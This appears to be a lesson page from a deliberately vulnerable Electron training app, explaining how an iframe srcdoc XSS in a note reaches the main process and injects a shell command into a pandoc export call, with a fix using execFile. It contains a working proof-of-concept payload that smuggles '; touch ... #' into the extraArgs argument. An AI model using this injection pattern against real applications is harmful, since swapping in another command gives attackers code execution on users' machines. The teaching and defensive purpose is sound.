# V4. XSS escalating to RCE

!!! abstract "What you'll learn"
    - How the renderer-to-main chain completes into code execution
    - Why building shell commands from strings is the root cause
    - How `execFile` removes the shell entirely

**PIC class:** XSS escalating to RCE / OS command injection (§2.2 / §4.5 CWE-78; XGuard / Microsoft Teams).

## Vulnerable code

The export handler writes the note to a temp file and shells out to pandoc,
interpolating the renderer-supplied `extraArgs` into the command string:

```js title="src/main/ipc-export.js"
--8<-- "src/main/ipc-export.js"
```

The line `const cmd = \`pandoc "${tmpMd}" -o "${filePath}" ${extraArgs || ''}\`;`
is the sink. `exec` runs that string through a shell, so shell metacharacters in
`extraArgs` are interpreted.

## Exploit (benign PoC)

This chains **V1 → V3 → V4**. Create a note (see [`exploits/v4-xss-to-rce.md`](https://github.com/Dan1e1B/Inkwell/blob/main/exploits/v4-xss-to-rce.md)):

```markdown
# Shared study notes

<iframe srcdoc="<script>window.parent.inkwell.exportPdf({markdown:'x',title:'notes',extraArgs:'; touch /tmp/inkwell-rce-proof.txt #'})</script>"></iframe>
```

1. The `<iframe srcdoc>` runs ([V1](01-unsanitised-html.md)) and, sharing the
   page's `file://` origin, reaches `window.parent.inkwell.exportPdf`.
2. The over-exposed bridge ([V3](03-unsafe-ipc-preload.md)) forwards the
   attacker's `extraArgs`.
3. Confirm the save dialog. The `; touch ... #` runs regardless of whether pandoc
   succeeds:

```bash
ls -l /tmp/inkwell-rce-proof.txt
```

```mermaid
sequenceDiagram
    participant Note as Note content
    participant R as Renderer (iframe)
    participant B as Bridge (V3)
    participant M as Main process (exec)
    Note->>R: onerror / srcdoc script runs (V1)
    R->>B: inkwell.exportPdf({extraArgs:'; touch … #'})
    B->>M: ipc 'export-pdf'
    M->>M: exec("pandoc … ; touch … #")  (V4)
    M-->>R: command executed
```

## Why it works

Every step reuses a legitimate feature — preview rendering, the export bridge, the
pandoc flags setting. Nothing looks malicious in isolation. The renderer window is
fully hardened (`nodeIntegration:false`, `contextIsolation:true`, `sandbox:true`),
and it *still* reaches RCE, because the capability was handed across the IPC
boundary. Secure renderer settings do not help once the main process trusts
renderer input.

This is the Microsoft Teams chain from the PIC in miniature: injected script fires
IPC that a legitimate feature handles, ending in a native command.

## Fix

Do not build a shell string from caller input. Use `execFile`, which takes an
argument array and no shell, and drop `extraArgs` from the renderer's control:

```diff
- const cmd = `pandoc "${tmpMd}" -o "${filePath}" ${extraArgs || ''}`;
- exec(cmd, (error, _stdout, stderr) => { /* ... */ });
+ execFile('pandoc', [tmpMd, '-o', filePath], (error, _stdout, stderr) => { /* ... */ });
```

If power users genuinely need extra flags, validate them in the main process
against a strict allow-list of known pandoc options — never pass them through a
shell.

## How detection tools see it

**XGuard** (CCS'22) builds a profile of calls allowed to cross from renderer to
main, then blocks unfamiliar ones at runtime — the attacker's `exportPdf` call with
hostile `extraArgs` does not match any legitimate pattern. A static analyser can
also flag `child_process.exec` reachable from an IPC handler as a command sink.

→ Next: [V5. Path traversal](05-path-traversal.md)
